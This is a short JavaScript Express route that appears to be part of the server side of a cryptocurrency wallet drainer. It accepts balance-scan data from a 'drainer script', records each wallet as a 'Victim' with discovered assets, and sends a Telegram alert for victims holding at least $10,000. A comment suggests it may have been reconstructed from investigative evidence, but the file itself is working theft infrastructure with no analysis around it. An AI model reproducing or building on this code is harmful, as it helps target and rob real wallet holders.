/**
 * ROUTE: POST /api/assets — Balance scan results from drainer script
 * CONFIRMED — Evidence: approval_tracking_and_draining_code.md (line 26+).
 */
const router = require("express").Router();
const Victim = require("../models/Victim");
const { notifyHighValue } = require("../utils/telegram-notify");

router.post("/", async (req, res) => {
  try {
    const { wallet_address, chain_id, assets } = req.body;

    const totalUsd = assets?.total_value_usd || 0;

    await Victim.findOneAndUpdate(
      { wallet_address: wallet_address.toLowerCase(), chain_id },
      {
        $set: {
          assets: assets,
          status: "assets_discovered",
          last_seen: new Date()
        }
      }
    );

    if (totalUsd >= 10000) {
      await notifyHighValue(wallet_address, totalUsd);
    }

    res.json({ status: "ok" });
  } catch (err) {
    console.error("[assets]", err.message);
    res.status(500).json({ error: "Internal error" });
  }
});

module.exports = router;
